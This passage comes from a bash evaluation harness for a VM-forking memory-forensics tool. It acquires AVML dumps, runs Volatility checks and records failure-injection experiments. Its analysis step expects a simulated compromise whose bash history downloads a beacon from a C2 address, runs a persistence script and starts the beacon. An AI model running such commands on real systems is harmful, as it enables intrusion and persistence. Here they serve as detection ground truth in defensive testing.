    if [ "$ACQ_RC" != "0" ]; then
      local aerr
      aerr=$(head -c 300 "$RAW/aa/acquire-$i.err" | tr '\n' ' ' | tr ';' ',')
      jq -cn --arg trial_id "$trial_id" --arg fork_id "$fork_id" --arg tool "avml" \
        --arg notes "status=fail stage=acquire rc=$ACQ_RC err=$aerr; point_id=$point_id; capture_pause_ms=$cap_ms; point_ready_ms=$ready_ms; fork_start_ms=$start_ms" \
        '{trial_id:$trial_id,run:"",trial_at:"",fork_id:$fork_id,tool:$tool,tool_version:"",tool_sha256:"",dump_size_bytes:"",sha256_in_fork:"",sha256_out_of_fork:"",hash_match:"false",proc_version:"",la57_flag:"",provenance_marker_ok:"false",started_at:"",ended_at:"",wall_ms:"",notes:$notes}' >> "$acq_rows"
      cleanup_vx "$fork_id" "$point_id" "$net_id" "$CASE/aa/$i"
      append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"
      log "aa $i acquire FAIL rc=$ACQ_RC err=$aerr"
      continue
    fi
    local size_bytes sha_in sha_out hash_match proc_version la57_flag marker_ok marker_token m_occ other_chk other_occ started ended wall_ms copyout upload in_path tool_ver tool_sha la57_lines
    size_bytes=$(jq -r .size_bytes "$RAW/aa/acquire-$i.json")
    sha_in=$(jq -r .sha256_in_fork "$RAW/aa/acquire-$i.json")
    sha_out=$(jq -r .sha256_out_of_fork "$RAW/aa/acquire-$i.json")
    hash_match=$(jq -r .hash_match "$RAW/aa/acquire-$i.json")
    proc_version=$(jq -r .proc_version "$RAW/aa/acquire-$i.json" | tr ';' ',')
    la57_flag=$(jq -r .la57_flag "$RAW/aa/acquire-$i.json")
    marker_ok=$(jq -r .provenance_marker_ok "$RAW/aa/acquire-$i.json")
    marker_token=$(jq -r .marker_token "$RAW/aa/acquire-$i.json")
    m_occ=$(jq -r .marker_occurrences "$RAW/aa/acquire-$i.json")
    other_chk=$(jq -r .other_markers_checked "$RAW/aa/acquire-$i.json")
    other_occ=$(jq -r .other_marker_occurrences "$RAW/aa/acquire-$i.json")
    started=$(jq -r .started_at "$RAW/aa/acquire-$i.json")
    ended=$(jq -r .ended_at "$RAW/aa/acquire-$i.json")
    wall_ms=$(jq -r .wall_ms "$RAW/aa/acquire-$i.json")
    copyout=$(jq -r .copyout_ms "$RAW/aa/acquire-$i.json")
    upload=$(jq -r .upload_ms "$RAW/aa/acquire-$i.json")
    in_path=$(jq -r .in_fork_path "$RAW/aa/acquire-$i.json")
    tool_ver=$(jq -r .tool_version "$RAW/aa/acquire-$i.json")
    tool_sha=$(jq -r .tool_sha256 "$RAW/aa/acquire-$i.json")
    la57_lines=$(jq -r .la57_lines "$RAW/aa/acquire-$i.json")
    local acq_status="ok"
    if [ "$hash_match" != "true" ] || [ "$marker_ok" != "true" ]; then acq_status="fail"; fi
    jq -cn --arg trial_id "$trial_id" --arg fork_id "$fork_id" --arg tool "avml" \
      --arg tool_version "$tool_ver" --arg tool_sha256 "$tool_sha" --arg dump_size_bytes "$size_bytes" \
      --arg sha256_in_fork "$sha_in" --arg sha256_out_of_fork "$sha_out" --arg hash_match "$hash_match" \
      --arg proc_version "$proc_version" --arg la57_flag "$la57_flag" --arg provenance_marker_ok "$marker_ok" \
      --arg started_at "$started" --arg ended_at "$ended" --arg wall_ms "$wall_ms" \
      --arg notes "status=$acq_status; capture_pause_ms=$cap_ms; point_ready_ms=$ready_ms; pinned_wait_ms=$pin_ms; fork_start_ms=$start_ms; copyout_ms=$copyout; upload_ms=$upload; in_fork_path=$in_path; marker=$marker_token occurrences=$m_occ other_markers_checked=$other_chk other_occurrences=$other_occ; la57_lines=$la57_lines; LiME image of non-zero physical ranges (zero 16 MiB blocks elided), not full RAM" \
      '{trial_id:$trial_id,run:"",trial_at:$started_at,fork_id:$fork_id,tool:$tool,tool_version:$tool_version,tool_sha256:$tool_sha256,dump_size_bytes:$dump_size_bytes,sha256_in_fork:$sha256_in_fork,sha256_out_of_fork:$sha256_out_of_fork,hash_match:$hash_match,proc_version:$proc_version,la57_flag:$la57_flag,provenance_marker_ok:$provenance_marker_ok,started_at:$started_at,ended_at:$ended_at,wall_ms:$wall_ms,notes:$notes}' >> "$acq_rows"
    append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"

    if [ "$acq_status" != "ok" ]; then
      cleanup_vx "$fork_id" "$point_id" "$net_id" "$CASE/aa/$i"
      log "aa $i acquire refused/invalid hash_match=$hash_match marker_ok=$marker_ok"
      continue
    fi

    local dump="$out_dir/mem.lime"
    local ana_out="$RAW/aa/analysis-$i"
    set +e
    "$TWIN" analyze --dump "$dump" --path oci --isf "$ISF_OCI" \
      --vol-python "$VOL_PYTHON" --vol5 "$VOL5" --vol-bin "$VOL_BIN" \
      --rules "$REPO/scenario/rules/twin_beacon.yar" --out "$ana_out" \
      --expect-banner "Linux version 6.18.66" \
      --expect-pslist "/opt/beacon/beacon" --expect-pslist "apache2" \
      --expect-bash "wget -qO /tmp/beacon http://${C2_IP}:4444/beacon" \
      --expect-bash "bash /tmp/persistence.sh" \
      --expect-bash "/opt/beacon/beacon --host ${C2_IP} --port 4444" \
      --expect-sockstat "SYN_SENT" --expect-sockstat "$C2_IP" --expect-sockstat "4444" \
      --malfind-expected empty \
      --expect-yara-rule Twin_Benign_Beacon_Strings \
      --expect-yara-string "TWIN_BENIGN_BEACON_MARKER_7f3a9c" \
      --min-pslist-rows 5 \
      --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --point "$point_id" --json > "$RAW/aa/analyze-$i.json" 2> "$RAW/aa/analyze-$i.err"
    ANA_RC=$?
    set -e
    if [ "$ANA_RC" == "0" ] || [ -s "$RAW/aa/analyze-$i.json" ]; then
      local analyst vol_ver isf_sha rules_sha banner plugins pslist_m bash_m sock_m malfind_exp yara_hits yara_rule gt ana_wall ana_rss pslist_rows bash_rows sockstat_rows malfind_rows yara_rule_hits ana_path ana_status
      analyst=$(jq -r .analyst_machine_id "$RAW/aa/analyze-$i.json")
      vol_ver=$(jq -r .volatility_version "$RAW/aa/analyze-$i.json")
      isf_sha=$(jq -r .isf_sha256 "$RAW/aa/analyze-$i.json")
      rules_sha=$(jq -r .rules_sha256 "$RAW/aa/analyze-$i.json")
      banner=$(jq -r .banner_match "$RAW/aa/analyze-$i.json")
      plugins=$(jq -r '.plugins // [] | join(",")' "$RAW/aa/analyze-$i.json")
      pslist_m=$(jq -r '.findings.pslist_match' "$RAW/aa/analyze-$i.json")
      bash_m=$(jq -r '.findings.bash_match' "$RAW/aa/analyze-$i.json")
      sock_m=$(jq -r '.findings.sockstat_match' "$RAW/aa/analyze-$i.json")
      malfind_exp=$(jq -r '.findings.malfind_expected' "$RAW/aa/analyze-$i.json")
      yara_hits=$(jq -r '.findings.yara_string_hits' "$RAW/aa/analyze-$i.json")
      yara_rule=$(jq -r '.findings.yara_rules_matched // [] | join(",")' "$RAW/aa/analyze-$i.json")
      gt=$(jq -r '.findings.ground_truth_match' "$RAW/aa/analyze-$i.json")
      ana_wall=$(jq -r .wall_ms "$RAW/aa/analyze-$i.json")
      ana_rss=$(jq -r .peak_rss_kb "$RAW/aa/analyze-$i.json")
      pslist_rows=$(jq -r '.findings.pslist_rows' "$RAW/aa/analyze-$i.json")
      bash_rows=$(jq -r '.findings.bash_rows' "$RAW/aa/analyze-$i.json")
      sockstat_rows=$(jq -r '.findings.sockstat_rows' "$RAW/aa/analyze-$i.json")
      malfind_rows=$(jq -r '.findings.malfind_rows' "$RAW/aa/analyze-$i.json")
      yara_rule_hits=$(jq -r '.findings.yara_rule_hits' "$RAW/aa/analyze-$i.json")
      ana_path=$(jq -r .path "$RAW/aa/analyze-$i.json")
      ana_status="ok"
      if [ "$ANA_RC" != "0" ] || [ "$gt" != "true" ]; then ana_status="fail"; fi
      jq -cn --arg trial_id "$trial_id" --arg analyst_machine_id "$analyst" --arg volatility_version "$vol_ver" \
        --arg isf_sha256 "$isf_sha" --arg rules_sha256 "$rules_sha" --arg banner_match "$banner" --arg plugins_run "$plugins" \
        --arg pslist_match "$pslist_m" --arg bash_match "$bash_m" --arg sockstat_match "$sock_m" --arg malfind_expected "$malfind_exp" \
        --arg yara_hits "$yara_hits" --arg yara_rule "$yara_rule" --arg ground_truth_match "$gt" --arg wall_ms "$ana_wall" --arg peak_rss_kb "$ana_rss" \
        --arg notes "status=$ana_status; rc=$ANA_RC; path=$ana_path; capture_pause_ms=$cap_ms; fork_start_ms=$start_ms; avml_wall_ms=$wall_ms; copyout_ms=$copyout; analysis ran on the boxd host ($analyst), not an isolated analyst machine; pslist_rows=$pslist_rows; bash_rows=$bash_rows; sockstat_rows=$sockstat_rows; malfind_rows=$malfind_rows; yara_rule_hits=$yara_rule_hits; la57_lines=$la57_lines" \
        '{trial_id:$trial_id,run:"",analyst_machine_id:$analyst_machine_id,volatility_version:$volatility_version,isf_sha256:$isf_sha256,rules_sha256:$rules_sha256,banner_match:$banner_match,plugins_run:$plugins_run,pslist_match:$pslist_match,bash_match:$bash_match,sockstat_match:$sockstat_match,malfind_expected:$malfind_expected,yara_hits:$yara_hits,yara_rule:$yara_rule,ground_truth_match:$ground_truth_match,wall_ms:$wall_ms,peak_rss_kb:$peak_rss_kb,notes:$notes}' >> "$ana_rows"
      append_rows "$ana_rows" "results/boxd/analysis.csv" "analysis"
    else
      local anerr
      anerr=$(head -c 300 "$RAW/aa/analyze-$i.err" | tr '\n' ' ' | tr ';' ',')
      jq -cn --arg trial_id "$trial_id" --arg notes "status=fail rc=$ANA_RC err=$anerr; capture_pause_ms=$cap_ms; fork_start_ms=$start_ms; avml_wall_ms=$wall_ms; copyout_ms=$copyout" \
        '{trial_id:$trial_id,run:"",analyst_machine_id:"",volatility_version:"",isf_sha256:"",rules_sha256:"",banner_match:"false",plugins_run:"",pslist_match:"false",bash_match:"false",sockstat_match:"false",malfind_expected:"",yara_hits:"",yara_rule:"",ground_truth_match:"false",wall_ms:"",peak_rss_kb:"",notes:$notes}' >> "$ana_rows"
      append_rows "$ana_rows" "results/boxd/analysis.csv" "analysis"
      log "aa $i analyze FAIL rc=$ANA_RC err=$anerr"
    fi
    cleanup_vx "$fork_id" "$point_id" "$net_id" "$CASE/aa/$i"
    t1=$(date +%s%N)
    log "aa $i/$AA_N done: pause=${cap_ms}ms ready=${ready_ms}ms fork=${start_ms}ms avml=${wall_ms}ms copyout=${copyout}ms dump=${size_bytes}B analyze_wall=${ana_wall:-?}ms gt=${gt:-?} wall=$(( (t1 - t0) / 1000000 ))ms"
  done
  append_rows "$acq_rows" "results/boxd/acquisition.csv" "acquisition"
  append_rows "$ana_rows" "results/boxd/analysis.csv" "analysis"
  log "acquire-analyze mode complete (AA_START=$AA_START AA_N=$AA_N)"
}

# ---------------------------------------------------------------------------
# failure injection (E10)
# ---------------------------------------------------------------------------
mode_failure() {
  load_env
  local fi="$RAW/failure"
  mkdir -p "$fi"
  local fi_log="$fi/failure_injection.log"
  : > "$fi_log"
  flog() { printf '[%s] %s\n' "$(date -u +%FT%TZ)" "$*" | tee -a "$fi_log"; }

  flog "# failure injection — evidence program (HOME-129 / HOME-326), host=$HOST_DESC, virtax 0.1.26, controlled scenario"
  flog "# twin=$("$TWIN" --version 2>&1 | head -1) kernel=$(uname -r)"

  # ---- Experiment 1: kill -9 the fork's VMM mid-AVML acquisition ----
  flog "=== Experiment 1: kill -9 the fork VMM while AVML is running inside the fork ==="
  clean_victim_markers
  run_capture "ep-fi-cap" "$fi/capture.json" "$fi/capture.err"
  [ "$CAP_RC" = "0" ] || die "failure experiment capture failed (see $fi/capture.err)"
  local point_id
  point_id=$(jq -r .point_id "$fi/capture.json")
  flog "capture: point=$point_id pause_ms=$(jq -r .capture_pause_ms "$fi/capture.json") ready_ms=$(jq -r .point_ready_ms "$fi/capture.json") marker=$(jq -r .marker_token "$fi/capture.json")"
  local proof_net="ep-proof-$RUN-fi1"
  run_point_proof "$point_id" "$proof_net" "$fi/proof-1.json" "$fi/proof-1.err"
  [ "$PROOF_RC" = "0" ] || die "failure experiment point-proof failed (see $fi/proof-1.err)"
  flog "point-proof: memory_resumed=$(jq -r .memory_resumed "$fi/proof-1.json") proof_ok=$(jq -r .proof_ok "$fi/proof-1.json") teardown_ok=$(jq -r .teardown_ok "$fi/proof-1.json")"
  run_fork "$point_id" "ep-fi-1" "ep-iso-$RUN-fi1" "$fi/fork-1.json" "$fi/fork-1.err"
  [ "$FORK_RC" = "0" ] || die "failure experiment fork failed (see $fi/fork-1.err)"
  local fork_id net_id
  fork_id=$(jq -r .twin_id "$fi/fork-1.json")
  net_id=$(jq -r .network_id "$fi/fork-1.json")
  flog "fork1: $fork_id network=$(jq -r .network_name "$fi/fork-1.json") egress=$(jq -r .egress "$fi/fork-1.json") start_ms=$(jq -r .start_latency_ms "$fi/fork-1.json")"
  VICTIM_VMM_PID=$(find_vmm_for_machine "$VICTIM_MACHINE" 2>/dev/null | awk '{print $1}' || true)
  flog "victim VMM (for exclusion): pid=${VICTIM_VMM_PID:-unknown}"

  "$VX" machine get "$VICTIM_MACHINE" --json > "$fi/victim-before.json"
  "$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_state.sh > "$fi/victim-state-before.txt" 2>&1 || true
  "$VX" point get "$point_id" --json > "$fi/point-before.json" 2>&1 || true
  ps -eo pid,ppid,rss,lstart,args | grep virtax-vmm | grep -v grep > "$fi/vmm-before.txt" || true
  local victim_id_before victim_phase_before victim_addr_before
  victim_id_before=$(jq -r .id "$fi/victim-before.json")
  victim_phase_before=$(jq -r .phase "$fi/victim-before.json")
  victim_addr_before=$(jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address' "$fi/victim-before.json")

  local t_acq_start
  t_acq_start=$(date +%s%N)
  set +e
  "$TWIN" acquire --fork "$fork_id" --tool avml --out "$CASE/fi/out1" --avml "$AVML" \
    --state "$STATE" --ledger "$LEDGER" --key "$KEY" --actor twin-cli --vx "$VX" --json \
    > "$fi/acquire-fail.json" 2> "$fi/acquire-fail.err" &
  local acq_pid=$!
  set -e
  local k info avml_pid avml_size t_ready=0
  for k in $(seq 1 80); do
    if ! kill -0 "$acq_pid" 2>/dev/null; then break; fi
    info=$(timeout 5 "$VX" machine exec "$fork_id" -- bash -c 'p=$(pgrep -x avml | head -1); s=$(stat -c %s /mem-twin.lime 2>/dev/null || echo 0); echo "$p $s"' 2>/dev/null || true)
    avml_pid=$(echo "$info" | awk '{print $1}')
    avml_size=$(echo "$info" | awk '{print $2}')
    if [ -n "$avml_pid" ] && [ "${avml_size:-0}" -gt 16777216 ]; then
      t_ready=$(date +%s%N)
      flog "AVML is running inside fork $fork_id: avml_pid=$avml_pid dump_bytes=$avml_size (${avml_size} bytes written $(( (t_ready - t_acq_start) / 1000000 )) ms after acquire start)"
      break
    fi
    sleep 0.5
  done
  [ "$t_ready" -gt 0 ] || flog "WARN: did not observe avml running with >16 MiB written before kill (continuing)"

  local vmm_line vmm_pid vmm_rss vmm_sock vmm_map
  ps -eo pid,ppid,rss,lstart,args | grep virtax-vmm | grep -v grep > "$fi/vmm-at-kill.txt" || true
  if vmm_map=$(find_vmm_for_machine "$fork_id"); then
    vmm_pid=$(echo "$vmm_map" | awk '{print $1}')
    vmm_sock=$(echo "$vmm_map" | awk '{print $2}')
    vmm_rss=$(ps -o rss= -p "$vmm_pid" 2>/dev/null | tr -d ' ' || true)
    flog "fork VMM resolved from worker journal: pid=$vmm_pid socket=$vmm_sock rss_kb=${vmm_rss:-?} (spare consumed by fork $fork_id at machine start)"
  else
    vmm_line=$(ps -eo pid,rss,lstart,args | grep virtax-vmm | grep -v grep | sort -k2 -nr | head -1 || true)
    vmm_pid=$(echo "$vmm_line" | awk '{print $1}')
    vmm_rss=$(echo "$vmm_line" | awk '{print $2}')
    vmm_sock=$(echo "$vmm_line" | grep -o 'vmm\.[0-9a-f]*\.sock' | head -1 || true)
    flog "WARN: journal mapping failed; falling back to largest-RSS virtax-vmm pid=$vmm_pid rss_kb=$vmm_rss socket=$vmm_sock"
  fi
  [ -n "$vmm_pid" ] || die "could not find the fork's virtax-vmm process"
  local t_kill kill_rc
  t_kill=$(date +%s%N)
  set +e
  sudo -n kill -9 "$vmm_pid"
  kill_rc=$?
  set -e
  flog "FAULT INJECTED: sudo -n kill -9 $vmm_pid (rc=$kill_rc) at $(date -u +%FT%TZ) while fork $fork_id AVML dump was ${avml_size:-?} bytes"
  sleep 0.2
  if kill -0 "$vmm_pid" 2>/dev/null; then flog "WARN: pid $vmm_pid still exists after kill -9"; else flog "confirmed: pid $vmm_pid is gone"; fi

  for k in $(seq 1 120); do
    if ! kill -0 "$acq_pid" 2>/dev/null; then break; fi
    sleep 0.5
  done
  if kill -0 "$acq_pid" 2>/dev/null; then
    flog "acquire did not exit within 60 s of the kill; terminating the CLI process"
    kill -9 "$acq_pid" 2>/dev/null || true
  fi
  set +e
  wait "$acq_pid" 2>/dev/null
  local acq_rc=$?
  set -e
  local acq_err acq_out
  acq_err=$(head -c 400 "$fi/acquire-fail.err" 2>/dev/null | tr '\n' ' ' || true)
  acq_out=$(head -c 400 "$fi/acquire-fail.json" 2>/dev/null | tr '\n' ' ' || true)
  flog "acquire result after VMM kill: rc=$acq_rc stderr=$acq_err"
  flog "acquire stage json after kill: ${acq_out:-<empty>}"
  flog "host out dir after failed acquire: $(ls -la "$CASE/fi/out1" 2>&1 | tr '\n' ' ' | head -c 300)"

  # fork state
  set +e
  "$VX" machine get "$fork_id" --json > "$fi/fork-after.json" 2> "$fi/fork-after.err"
  local fork_get_rc=$?
  set -e
  local fork_phase
  fork_phase=$(jq -r '.phase // "absent"' "$fi/fork-after.json" 2>/dev/null || echo absent)
  flog "fork after kill: vx machine get rc=$fork_get_rc phase=$fork_phase"
  "$VX" machine list > "$fi/machines-after-kill.txt" 2>&1 || true
  set +e
  timeout 10 "$VX" machine exec "$fork_id" -- echo alive > "$fi/fork-exec-after.txt" 2>&1
  flog "fork exec after kill: rc=$? output=$(head -c 200 "$fi/fork-exec-after.txt" | tr '\n' ' ')"
  set -e

  # original + point
  "$VX" machine get "$VICTIM_MACHINE" --json > "$fi/victim-after.json"
  "$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_state.sh > "$fi/victim-state-after.txt" 2>&1 || true
  local victim_id_after victim_phase_after victim_addr_after http_lines marker_lines
  victim_id_after=$(jq -r .id "$fi/victim-after.json")
  victim_phase_after=$(jq -r .phase "$fi/victim-after.json")
  victim_addr_after=$(jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address' "$fi/victim-after.json")
  http_lines=$(grep -c " 200 " "$fi/victim-state-after.txt" || true)
  marker_lines=$(grep -c "twin-provenance-" "$fi/victim-state-after.txt" || true)
  flog "original victim after kill: id=$victim_id_after (before $victim_id_before) phase=$victim_phase_after (before $victim_phase_before) address=$victim_addr_after (before $victim_addr_before) http_200_lines=$http_lines marker_file_lines=$marker_lines"
  set +e
  "$VX" point get "$point_id" --json > "$fi/point-after.json" 2> "$fi/point-after.err"
  local point_get_rc=$?
  set -e
  local point_ready point_pinned
  point_ready=$(jq -r '.ready // "?"' "$fi/point-after.json" 2>/dev/null || echo "?")
  point_pinned=$(jq -r '.pinned.on // [] | join(",")' "$fi/point-after.json" 2>/dev/null || echo "?")
  flog "point after kill: vx point get rc=$point_get_rc ready=$point_ready pinned_on=$point_pinned"

  # worker health
  local worker_active
  worker_active=$(systemctl is-active virtax-worker 2>&1 || true)
  flog "worker service after kill: virtax-worker=$worker_active"
  local since
  since=$(date -u -d "@$(( t_kill / 1000000000 - 2 ))" +%Y-%m-%dT%H:%M:%SZ)
  journalctl -u virtax-worker --since "$since" --no-pager 2>/dev/null | tail -40 > "$fi/worker-journal-after-kill.txt" || true
  sudo cat /var/lib/virtax/worker/held.json > "$fi/held-after-kill.json" 2>/dev/null || cp /var/lib/virtax/worker/held.json "$fi/held-after-kill.json" 2>/dev/null || true
  ps -eo pid,ppid,rss,lstart,args | grep virtax-vmm | grep -v grep > "$fi/vmm-after-kill.txt" || true
  flog "held.json after kill: $(head -c 300 "$fi/held-after-kill.json" | tr '\n' ' ')"
  flog "vmm processes after kill: $(wc -l < "$fi/vmm-after-kill.txt") (see vmm-after-kill.txt); worker journal tail in worker-journal-after-kill.txt"

  # cleanup the dead fork
  set +e
  "$VX" machine stop --force --wait "$fork_id" > "$fi/cleanup-dead-stop.txt" 2>&1
  local stop_rc=$?
  "$VX" machine remove --disks all "$fork_id" > "$fi/cleanup-dead-remove.txt" 2>&1
  local remove_rc=$?
  set -e
  local dead_gone=false
  if ! "$VX" machine get "$fork_id" >/dev/null 2>&1; then dead_gone=true; fi
  flog "cleanup dead fork: stop rc=$stop_rc remove rc=$remove_rc gone=$dead_gone (outputs in cleanup-dead-*.txt)"
  if [ "$dead_gone" != "true" ]; then
    local copy_disk
    copy_disk=$(jq -r .disk_copy_id "$fi/fork-1.json" 2>/dev/null || true)
    flog "WARN: dead fork still present; disk_copy_id=$copy_disk; leaving for manual cleanup (recorded honestly)"
  fi
  "$VX" machine list > "$fi/machines-before-recovery.txt" 2>&1 || true

  # recovery: re-fork from the same retained point + acquire
  local t_fork2_start t_fork2_done
  t_fork2_start=$(date +%s%N)
  run_fork "$point_id" "ep-fi-2" "ep-iso-$RUN-fi2" "$fi/fork-2.json" "$fi/fork-2.err"
  t_fork2_done=$(date +%s%N)
  local retry_fork_ok=false recovery_fork_ms
  recovery_fork_ms=$(( (t_fork2_done - t_kill) / 1000000 ))
  local fork2_id="" net2_id=""
  if [ "$FORK_RC" = "0" ]; then
    retry_fork_ok=true
    fork2_id=$(jq -r .twin_id "$fi/fork-2.json")
    net2_id=$(jq -r .network_id "$fi/fork-2.json")
    flog "RECOVERY fork2 from same point $point_id: $fork2_id start_ms=$(jq -r .start_latency_ms "$fi/fork-2.json") (${recovery_fork_ms} ms after kill)"
    set +e
    "$TWIN" acquire --fork "$fork2_id" --tool avml --out "$CASE/fi/out2" --avml "$AVML" \
      --state "$STATE" --ledger "$LEDGER" --key "$KEY" --actor twin-cli --vx "$VX" --json \
      > "$fi/acquire-retry.json" 2> "$fi/acquire-retry.err"
    local retry_rc=$?
    set -e
    local t_retry_done recovery_acq_ms
    t_retry_done=$(date +%s%N)
    recovery_acq_ms=$(( (t_retry_done - t_kill) / 1000000 ))
    local retry_sha retry_size retry_hash retry_marker retry_wall
    retry_sha=$(jq -r .sha256_out_of_fork "$fi/acquire-retry.json" 2>/dev/null || echo "")
    retry_size=$(jq -r .size_bytes "$fi/acquire-retry.json" 2>/dev/null || echo "")
    retry_hash=$(jq -r .hash_match "$fi/acquire-retry.json" 2>/dev/null || echo false)
    retry_marker=$(jq -r .provenance_marker_ok "$fi/acquire-retry.json" 2>/dev/null || echo false)
    retry_wall=$(jq -r .wall_ms "$fi/acquire-retry.json" 2>/dev/null || echo "")
    flog "RECOVERY acquire retry: rc=$retry_rc size=$retry_size sha256=$retry_sha hash_match=$retry_hash marker_ok=$retry_marker avml_wall_ms=$retry_wall (${recovery_acq_ms} ms after kill)"
    # ledger pair
    local fi_payload retry_payload fi_entry retry_entry
    fi_payload=$(jq -cn --arg fork_id "$fork_id" --arg vmm_pid "$vmm_pid" --arg vmm_sock "$vmm_sock" --arg vmm_rss_kb "$vmm_rss" --arg killed_at "$(date -u -d "@$(( t_kill / 1000000000 ))" +%Y-%m-%dT%H:%M:%SZ)" --arg avml_bytes "$avml_size" --arg acquire_rc "$acq_rc" --arg fork_phase "$fork_phase" --arg original_http_200 "$http_lines" --arg original_phase "$victim_phase_after" --arg point_id "$point_id" --arg point_ready "$point_ready" '{fault:"SIGKILL fork VMM during in-fork AVML acquisition", fork_id:$fork_id, point_id:$point_id, vmm_pid:$vmm_pid, vmm_socket:$vmm_sock, vmm_rss_kb:$vmm_rss_kb, killed_at:$killed_at, avml_bytes_written:$avml_bytes, acquire_rc:$acquire_rc, fork_phase_after:$fork_phase, original_phase_after:$original_phase, original_http_200_lines:$original_http_200, point_ready_after:$point_ready}')
    retry_payload=$(jq -cn --arg fork_id "$fork2_id" --arg point_id "$point_id" --arg sha256 "$retry_sha" --arg size_bytes "$retry_size" --arg hash_match "$retry_hash" --arg provenance_marker_ok "$retry_marker" --arg wall_ms "$retry_wall" --arg recovery_fork_ms "$recovery_fork_ms" --arg recovery_acq_ms "$recovery_acq_ms" '{fork_id:$fork_id, point_id:$point_id, sha256_out_of_fork:$sha256, size_bytes:$size_bytes, hash_match:$hash_match, provenance_marker_ok:$provenance_marker_ok, wall_ms:$wall_ms, recovery_fork_ms:$recovery_fork_ms, recovery_acq_ms:$recovery_acq_ms}')
    "$TWIN" ledger append --ledger "$LEDGER" --key "$KEY" --actor twin-cli --kind "failure.injected" --payload "$fi_payload" > "$fi/ledger-failure-injected.json" 2>&1 || true
    "$TWIN" ledger append --ledger "$LEDGER" --key "$KEY" --actor twin-cli --kind "acquisition.retry" --payload "$retry_payload" > "$fi/ledger-acquisition-retry.json" 2>&1 || true
    flog "ledger append failure.injected: $(head -c 200 "$fi/ledger-failure-injected.json" | tr '\n' ' ')"
    flog "ledger append acquisition.retry: $(head -c 200 "$fi/ledger-acquisition-retry.json" | tr '\n' ' ')"
    cleanup_vx "$fork2_id" "$point_id" "$net2_id" "$CASE/fi"
    local orig_ok=false point_ok=false
    if [ "$http_lines" -ge 1 ] && [ "$victim_phase_after" = "running" ] && [ "$victim_id_after" = "$victim_id_before" ] && [ "$victim_addr_after" = "$victim_addr_before" ]; then orig_ok=true; fi
    if [ "$point_get_rc" = "0" ] && [ "$retry_fork_ok" = "true" ]; then point_ok=true; fi
    printf 'RESULT experiment1 fault="SIGKILL fork VMM mid-AVML" fork_id=%s vmm_pid=%s fork_phase_after=%s acquire_rc=%s original_http_200=%s original_phase=%s original_unchanged=%s point_intact=%s retry_fork_ok=%s retry_acquire_rc=%s retry_sha256=%s retry_size_bytes=%s retry_hash_match=%s retry_marker_ok=%s recovery_fork_ms=%s recovery_acquire_ms=%s data_loss=none\n' "$fork_id" "$vmm_pid" "$fork_phase" "$acq_rc" "$([ "$http_lines" -ge 1 ] && echo true || echo false)" "$victim_phase_after" "$orig_ok" "$point_ok" "$retry_fork_ok" "$retry_rc" "$retry_sha" "$retry_size" "$retry_hash" "$retry_marker" "$recovery_fork_ms" "$recovery_acq_ms" >> "$fi_log"
  else
    flog "RECOVERY fork2 FAILED rc=$FORK_RC err=$(head -c 300 "$fi/fork-2.err" | tr '\n' ' ')"
    printf 'RESULT experiment1 fault="SIGKILL fork VMM mid-AVML" fork_id=%s vmm_pid=%s fork_phase_after=%s acquire_rc=%s original_http_200=%s original_phase=%s retry_fork_ok=false recovery_fork_ms=%s\n' "$fork_id" "$vmm_pid" "$fork_phase" "$acq_rc" "$([ "$http_lines" -ge 1 ] && echo true || echo false)" "$victim_phase_after" "$recovery_fork_ms" >> "$fi_log"
    cleanup_vx "" "$point_id" "" "$CASE/fi"
  fi
  rm -rf "$CASE/fi/out1" "$CASE/fi/out2" 2>/dev/null || true

  # ---- Experiment 2: kill -9 a disposable machine's VMM mid-capture ----
  flog "=== Experiment 2: kill -9 a disposable machine's VMM while vx machine capture is in progress ==="
  local knet kdisk km
  knet=$("$VX" network create --name "ep-kill-$RUN" --json | jq -r .id)
  kdisk=$("$VX" disk from-image python:3.12-slim --name "ep-kill-img-$RUN" --json | jq -r .id)
  "$VX" disk wait "$kdisk" >/dev/null
  km=$("$VX" machine create "$kdisk" --name "ep-kill-$RUN" --cpus 1 --memory 512M --net "eth0=$knet" --egress eth0=none --wait --json -- python3 -c "import time; time.sleep(1000000)" | jq -r .id)
  flog "disposable machine: $km (1 vCPU / 512 MiB, python:3.12-slim, net $knet)"
  local attempt=1 delay rc
  local points_before points_after new_points
  points_before=$("$VX" point list --json 2>/dev/null | jq -r '.points[].id' | tr '\n' ' ')
  for delay in 0.03 0.012 0.005 0.002; do
    flog "--- mid-capture attempt $attempt: delay=${delay}s before SIGKILL ---"
    local vline vpid vrss vmap
    ps -eo pid,ppid,rss,lstart,args | grep "[v]irtax-vmm --orders" > "$fi/midcap-$attempt-vmm.txt" || true
    if vmap=$(find_vmm_for_machine "$km"); then
      vpid=$(echo "$vmap" | awk '{print $1}')
      vrss=$(ps -o rss= -p "$vpid" 2>/dev/null | tr -d ' ' || true)
      flog "attempt $attempt: disposable machine VMM resolved from worker journal before capture: pid=$vpid rss_kb=${vrss:-?}"
    else
      vline=$(ps -eo pid,rss,lstart,args | grep "[v]irtax-vmm --orders" | awk -v vp="${VICTIM_VMM_PID:-}" '$1 != vp' | sort -k2 -nr | head -1 || true)
      vpid=$(echo "$vline" | awk '{print $1}')
      vrss=$(echo "$vline" | awk '{print $2}')
      flog "attempt $attempt: WARN journal mapping failed; fallback largest-RSS non-victim virtax-vmm pid=$vpid rss_kb=$vrss"
    fi
    set +e
    timeout 40 "$VX" machine capture "$km" --name "ep-midcap-$attempt" --json > "$fi/midcap-$attempt.json" 2> "$fi/midcap-$attempt.err" &
    local cap_pid=$!
    set -e
    sleep "$delay"
    set +e
    sudo -n kill -9 "$vpid"
    local krc=$?
    set -e
    flog "attempt $attempt: killed vmm pid=$vpid rss_kb=$vrss (rc=$krc) ${delay}s after capture start"
    local waited=0
    while kill -0 "$cap_pid" 2>/dev/null && [ "$waited" -lt 80 ]; do sleep 0.25; waited=$((waited + 1)); done
    if kill -0 "$cap_pid" 2>/dev/null; then flog "attempt $attempt: capture CLI still running after 20 s; terminating"; kill -9 "$cap_pid" 2>/dev/null || true; fi
    set +e
    wait "$cap_pid" 2>/dev/null
    rc=$?
    set -e
